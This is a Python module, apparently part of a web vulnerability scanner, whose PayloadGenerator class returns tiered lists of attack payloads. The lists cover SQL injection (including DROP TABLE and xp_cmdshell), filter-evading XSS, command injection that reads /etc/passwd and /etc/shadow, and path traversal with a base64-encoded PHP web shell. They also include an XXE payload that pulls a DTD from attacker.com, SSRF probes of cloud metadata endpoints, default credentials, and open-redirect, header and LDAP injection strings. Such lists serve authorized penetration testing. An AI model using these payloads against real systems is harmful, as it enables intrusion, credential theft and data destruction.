"""
Attack Payload Generator
Comprehensive payloads for SQL Injection, XSS, Command Injection, and more
"""

from typing import List, Dict, Any, Optional
from urllib.parse import quote
import base64
import random


class PayloadGenerator:
    """Generate sophisticated attack payloads for various vulnerability types"""
    
    @staticmethod
    def get_sql_injection_payloads(level: str = "standard") -> List[str]:
        """
        Generate SQL injection payloads
        Levels: basic, standard, advanced, brutal
        """
        basic_payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "' OR 1=1#",
            "admin'--",
            "' OR 'x'='x",
            "1' OR '1'='1",
            "' OR ''='",
            "1 OR 1=1",
            "' OR 1=1/*",
            "') OR ('1'='1",
        ]
        
        standard_payloads = basic_payloads + [
            # Authentication bypass
            "admin'/*",
            "' OR 1=1 LIMIT 1--",
            "' OR 1=1 LIMIT 1#",
            "admin' OR '1'='1'--",
            "admin' OR '1'='1'#",
            "' OR 1=1--+",
            "' OR 1=1-- -",
            
            # Union-based
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL, NULL--",
            "' UNION SELECT NULL, NULL, NULL--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT 1,2,3,4,5--",
            "' UNION ALL SELECT NULL--",
            "' UNION ALL SELECT NULL, NULL--",
            "1' UNION SELECT username, password FROM users--",
            
            # Error-based
            "' AND 1=CONVERT(int, @@version)--",
            "' AND 1=1--",
            "' AND 1=2--",
            "' AND 'a'='a",
            "' AND 'a'='b",
        ]
        
        advanced_payloads = standard_payloads + [
            # Boolean-based blind
            "' AND (SELECT COUNT(*) FROM information_schema.tables) > 0--",
            "' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'--",
            "' AND (SELECT LENGTH(password) FROM users WHERE username='admin')>5--",
            "' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--",
            
            # Time-based blind
            "' AND SLEEP(5)--",
            "' AND (SELECT SLEEP(5))--",
            "'; WAITFOR DELAY '0:0:5'--",
            "' AND pg_sleep(5)--",
            "' OR SLEEP(5)--",
            "1' AND SLEEP(5)#",
            
            # Stacked queries
            "'; DROP TABLE users;--",
            "'; INSERT INTO users VALUES('hacker','hacked');--",
            "'; UPDATE users SET password='hacked' WHERE username='admin';--",
            
            # Database-specific
            # MySQL
            "' UNION SELECT @@version, NULL--",
            "' UNION SELECT user(), database()--",
            "' UNION SELECT table_name, NULL FROM information_schema.tables--",
            
            # PostgreSQL
            "' UNION SELECT version(), NULL--",
            "' UNION SELECT current_user, current_database()--",
            
            # SQL Server
            "' UNION SELECT @@version, NULL--",
            "'; EXEC xp_cmdshell('whoami');--",
            
            # Oracle
            "' UNION SELECT banner, NULL FROM v$version--",
            "' UNION SELECT user, NULL FROM dual--",
        ]
        
        brutal_payloads = advanced_payloads + [
            # Heavy evasion techniques
            "'/**/OR/**/1=1--",
            "'%20OR%201=1--",
            "'%09OR%091=1--",
            "'%0AOR%0A1=1--",
            "'%0DOR%0D1=1--",
            "'%00OR%001=1--",
            "' OR 1=1--".replace(" ", "/**/"),
            
            # Case variation
            "' oR 1=1--",
            "' Or 1=1--",
            "' OR 1=1--",
            
            # Alternative encodings
            "' OR 1=1%23",
            "' OR 1=1%2D%2D",
            
            # Nested comments
            "' OR/*comment*/1=1--",
            "' OR/*!50000 1=1*/--",
            
            # Scientific notation
            "' OR 1e0=1e0--",
            "' OR 1.0=1.0--",
            
            # Unicode bypass
            "' OR ＇1＇=＇1",
            
            # Double encoding
            "%27%20OR%20%271%27%3D%271",
            "%252727%2520OR%2520%25271%2527%253D%25271",
        ]
        
        if level == "basic":
            return basic_payloads
        elif level == "standard":
            return standard_payloads
        elif level == "advanced":
            return advanced_payloads
        elif level == "brutal":
            return brutal_payloads
        else:
            return standard_payloads
    
    @staticmethod
    def get_xss_payloads(level: str = "standard") -> List[str]:
        """
        Generate XSS payloads
        Levels: basic, standard, advanced, brutal
        """
        basic_payloads = [
            "<script>alert('XSS')</script>",
            "<script>alert(1)</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<body onload=alert('XSS')>",
        ]
        
        standard_payloads = basic_payloads + [
            # Event handlers
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "<body onload=alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            "<select onfocus=alert(1) autofocus>",
            "<textarea onfocus=alert(1) autofocus>",
            "<video><source onerror=alert(1)>",
            "<audio src=x onerror=alert(1)>",
            "<details open ontoggle=alert(1)>",
            "<marquee onstart=alert(1)>",
            "<iframe onload=alert(1)>",
            
            # Script variations
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<script>alert(`XSS`)</script>",
            "<script>alert(/XSS/)</script>",
            "<script>confirm('XSS')</script>",
            "<script>prompt('XSS')</script>",
            
            # Attribute injection
            "' onfocus=alert(1) autofocus='",
            "\" onfocus=alert(1) autofocus=\"",
            "' onmouseover=alert(1) '",
            "\" onmouseover=alert(1) \"",
        ]
        
        advanced_payloads = standard_payloads + [
            # Filter bypass - case variations
            "<ScRiPt>alert(1)</sCrIpT>",
            "<SCRIPT>alert(1)</SCRIPT>",
            "<scr<script>ipt>alert(1)</scr</script>ipt>",
            
            # Filter bypass - encoding
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<script>eval(atob('YWxlcnQoMSk='))</script>",
            "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
            
            # Filter bypass - alternative tags
            "<iframe src=javascript:alert(1)>",
            "<object data=javascript:alert(1)>",
            "<embed src=javascript:alert(1)>",
            "<a href=javascript:alert(1)>click</a>",
            
            # SVG-based
            "<svg><script>alert(1)</script></svg>",
            "<svg><animate onbegin=alert(1)>",
            "<svg><set onbegin=alert(1)>",
            
            # Data URI
            "<a href='data:text/html,<script>alert(1)</script>'>click</a>",
            "<iframe src='data:text/html,<script>alert(1)</script>'>",
            
            # Template literals
            "<script>alert`1`</script>",
            "<img src=x onerror=alert`1`>",
            
            # DOM clobbering
            "<form id=window><input name=alert value=1>",
        ]
        
        brutal_payloads = advanced_payloads + [
            # Heavy filter bypass
            "<<script>script>alert(1)<</script>/script>",
            "<script x>alert(1)</script>",
            "<script>/*</script><script>*/alert(1)</script>",
            
            # Unicode/HTML entities
            "<script>\\u0061lert(1)</script>",
            "<script>\\x61lert(1)</script>",
            "&lt;script&gt;alert(1)&lt;/script&gt;",
            "&#60;script&#62;alert(1)&#60;/script&#62;",
            "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
            
            # Null bytes
            "<scr\\x00ipt>alert(1)</script>",
            "<scr\\0ipt>alert(1)</script>",
            
            # Newline/tab injection
            "<script\\n>alert(1)</script>",
            "<script\\t>alert(1)</script>",
            "<script\\r>alert(1)</script>",
            
            # Expression-based
            "<style>*{background:url(javascript:alert(1))}</style>",
            
            # Polyglot payloads
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//",
            "'\"-->]]>*/-->",
            
            # Cookie stealing payload (safe version - just alerts)
            "<script>alert(document.cookie)</script>",
            "<img src=x onerror=alert(document.cookie)>",
        ]
        
        if level == "basic":
            return basic_payloads
        elif level == "standard":
            return standard_payloads
        elif level == "advanced":
            return advanced_payloads
        elif level == "brutal":
            return brutal_payloads
        else:
            return standard_payloads
    
    @staticmethod
    def get_command_injection_payloads(level: str = "standard") -> List[str]:
        """Generate command injection payloads"""
        basic_payloads = [
            "; ls",
            "| ls",
            "& dir",
            "; whoami",
            "| whoami",
            "& whoami",
        ]
        
        standard_payloads = basic_payloads + [
            # Unix commands
            "; ls -la",
            "| cat /etc/passwd",
            "; cat /etc/passwd",
            "& cat /etc/passwd",
            "; id",
            "| id",
            "; uname -a",
            "| uname -a",
            "; pwd",
            "; ps aux",
            
            # Windows commands
            "& dir",
            "| dir",
            "& type C:\\Windows\\System32\\drivers\\etc\\hosts",
            "& whoami",
            "& systeminfo",
            "& net user",
            
            # Command chaining
            "|| ls",
            "&& ls",
            "$(ls)",
            "`ls`",
            
            # Bypass attempts
            ";${IFS}ls",
            "|${IFS}ls",
            ";$IFS'ls'",
        ]
        
        advanced_payloads = standard_payloads + [
            # Encoded
            ";%20ls",
            "|%20ls",
            "%0als",
            "%0dls",
            
            # Nested
            "$(echo ls)",
            "`echo ls`",
            ";$(whoami)",
            
            # File operations
            "; cat /etc/shadow",
            "| head -n 20 /etc/passwd",
            "; find / -name '*.conf' 2>/dev/null",
            
            # Network commands (safe)
            "; ifconfig",
            "; ip addr",
            "& ipconfig",
            
            # Process listing
            "; ps -ef",
            "; top -bn1",
            "& tasklist",
        ]
        
        if level == "basic":
            return basic_payloads
        elif level == "standard":
            return standard_payloads
        else:
            return advanced_payloads
    
    @staticmethod
    def get_path_traversal_payloads(level: str = "standard") -> List[str]:
        """Generate path traversal payloads"""
        basic_payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "....//....//....//etc/passwd",
            "../../../../../../../etc/passwd",
        ]
        
        standard_payloads = basic_payloads + [
            # Unix paths
            "../../../../../../etc/passwd",
            "../../../../../../../etc/shadow",
            "../../../../../../etc/hosts",
            "../../../../../../var/log/apache2/access.log",
            "../../../../../../var/log/auth.log",
            "../../../../../../proc/self/environ",
            "../../../../../../proc/version",
            
            # Windows paths
            "..\\..\\..\\..\\..\\..\\windows\\system.ini",
            "..\\..\\..\\..\\..\\..\\windows\\win.ini",
            "..\\..\\..\\..\\..\\..\\boot.ini",
            
            # Encoded
            "..%2f..%2f..%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%c0%af..%c0%af..%c0%afetc/passwd",
            
            # Null byte (older PHP)
            "../../../etc/passwd%00",
            "../../../etc/passwd%00.jpg",
            "../../../etc/passwd%00.png",
            
            # Wrapper bypasses
            "....//....//....//etc/passwd",
            "....//..//..//..//etc/passwd",
            "..;/..;/..;/etc/passwd",
        ]
        
        advanced_payloads = standard_payloads + [
            # PHP wrappers
            "php://filter/convert.base64-encode/resource=index.php",
            "php://filter/read=string.rot13/resource=index.php",
            "php://input",
            "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
            
            # Expect wrapper
            "expect://id",
            
            # File protocol
            "file:///etc/passwd",
            "file:///c:/windows/win.ini",
            
            # Zip wrapper
            "zip://shell.jpg%23payload.php",
            "phar://shell.phar/payload.php",
        ]
        
        if level == "basic":
            return basic_payloads
        elif level == "standard":
            return standard_payloads
        else:
            return advanced_payloads
    
    @staticmethod
    def get_csrf_payloads() -> List[Dict[str, str]]:
        """Generate CSRF test configurations"""
        return [
            {"method": "POST", "content_type": "application/x-www-form-urlencoded"},
            {"method": "POST", "content_type": "multipart/form-data"},
            {"method": "POST", "content_type": "text/plain"},
            {"method": "POST", "content_type": "application/json"},
        ]
    
    @staticmethod
    def get_xxe_payloads() -> List[str]:
        """Generate XXE payloads"""
        return [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><foo>&xxe;</foo>',
        ]
    
    @staticmethod
    def get_ssrf_payloads() -> List[str]:
        """Generate SSRF payloads"""
        return [
            "http://127.0.0.1",
            "http://localhost",
            "http://127.0.0.1:22",
            "http://127.0.0.1:3306",
            "http://127.0.0.1:6379",
            "http://127.0.0.1:27017",
            "http://[::1]",
            "http://0.0.0.0",
            "http://169.254.169.254",  # AWS metadata
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal",  # GCP metadata
            "file:///etc/passwd",
            "dict://127.0.0.1:6379/info",
            "gopher://127.0.0.1:6379/_INFO",
        ]
    
    @staticmethod
    def get_authentication_bypass_payloads() -> List[Dict[str, str]]:
        """Generate authentication bypass payloads"""
        return [
            {"username": "admin", "password": "admin"},
            {"username": "admin", "password": "password"},
            {"username": "admin", "password": "123456"},
            {"username": "admin", "password": "admin123"},
            {"username": "administrator", "password": "administrator"},
            {"username": "root", "password": "root"},
            {"username": "root", "password": "toor"},
            {"username": "test", "password": "test"},
            {"username": "guest", "password": "guest"},
            {"username": "admin' --", "password": "anything"},
            {"username": "admin'/*", "password": "anything"},
            {"username": "' OR '1'='1' --", "password": "anything"},
            {"username": "' OR 1=1 --", "password": "anything"},
            {"username": "admin", "password": "' OR '1'='1"},
        ]
    
    @staticmethod
    def get_open_redirect_payloads() -> List[str]:
        """Generate open redirect payloads"""
        return [
            "//evil.com",
            "https://evil.com",
            "//evil.com/%2f..",
            "/\\evil.com",
            "////evil.com",
            "https:evil.com",
            "//evil%E3%80%82com",
            "//%0d%0aevil.com",
            "//evil.com\\@good.com",
            "https://good.com@evil.com",
            "https://evil.com#good.com",
            "https://evil.com?good.com",
            "data:text/html,<script>alert(1)</script>",
            "javascript:alert(1)",
        ]
    
    @staticmethod
    def get_header_injection_payloads() -> List[str]:
        """Generate HTTP header injection payloads"""
        return [
            "value\r\nX-Injected: header",
            "value%0d%0aX-Injected:%20header",
            "value\r\n\r\n<script>alert(1)</script>",
            "value%0d%0a%0d%0a<script>alert(1)</script>",
            "value\nX-Injected: header",
            "value%0aX-Injected: header",
        ]
    
    @staticmethod
    def get_ldap_injection_payloads() -> List[str]:
        """Generate LDAP injection payloads"""
        return [
            "*",
            "*)(&",
            "*)(uid=*))(|(uid=*",
            "*()|%26'",
            "admin)(&)",
            "admin)(|(password=*))",
            "x])(|(cn=*",
        ]
    
    @staticmethod
    def get_all_payloads(vuln_type: str, level: str = "standard") -> List[str]:
        """Get payloads for a specific vulnerability type"""
        payload_map = {
            "sqli": PayloadGenerator.get_sql_injection_payloads,
            "sql_injection": PayloadGenerator.get_sql_injection_payloads,
            "sql": PayloadGenerator.get_sql_injection_payloads,
            "xss": PayloadGenerator.get_xss_payloads,
            "cross_site_scripting": PayloadGenerator.get_xss_payloads,
            "command_injection": PayloadGenerator.get_command_injection_payloads,
            "cmd": PayloadGenerator.get_command_injection_payloads,
            "rce": PayloadGenerator.get_command_injection_payloads,
            "path_traversal": PayloadGenerator.get_path_traversal_payloads,
            "lfi": PayloadGenerator.get_path_traversal_payloads,
            "directory_traversal": PayloadGenerator.get_path_traversal_payloads,
            "ssrf": lambda l: PayloadGenerator.get_ssrf_payloads(),
            "xxe": lambda l: PayloadGenerator.get_xxe_payloads(),
            "open_redirect": lambda l: PayloadGenerator.get_open_redirect_payloads(),
            "header_injection": lambda l: PayloadGenerator.get_header_injection_payloads(),
            "ldap": lambda l: PayloadGenerator.get_ldap_injection_payloads(),
        }
        
        getter = payload_map.get(vuln_type.lower())
        if getter:
            try:
                return getter(level)
            except TypeError:
                return getter()
        return []
    
    @staticmethod
    def encode_payload(payload: str, encoding: str = "url") -> str:
        """Encode a payload with specified encoding"""
        if encoding == "url":
            return quote(payload)
        elif encoding == "double_url":
            return quote(quote(payload))
        elif encoding == "base64":
            return base64.b64encode(payload.encode()).decode()
        elif encoding == "html":
            return "".join(f"&#{ord(c)};" for c in payload)
        elif encoding == "hex":
            return "".join(f"\\x{ord(c):02x}" for c in payload)
        elif encoding == "unicode":
            return "".join(f"\\u{ord(c):04x}" for c in payload)
        else:
            return payload
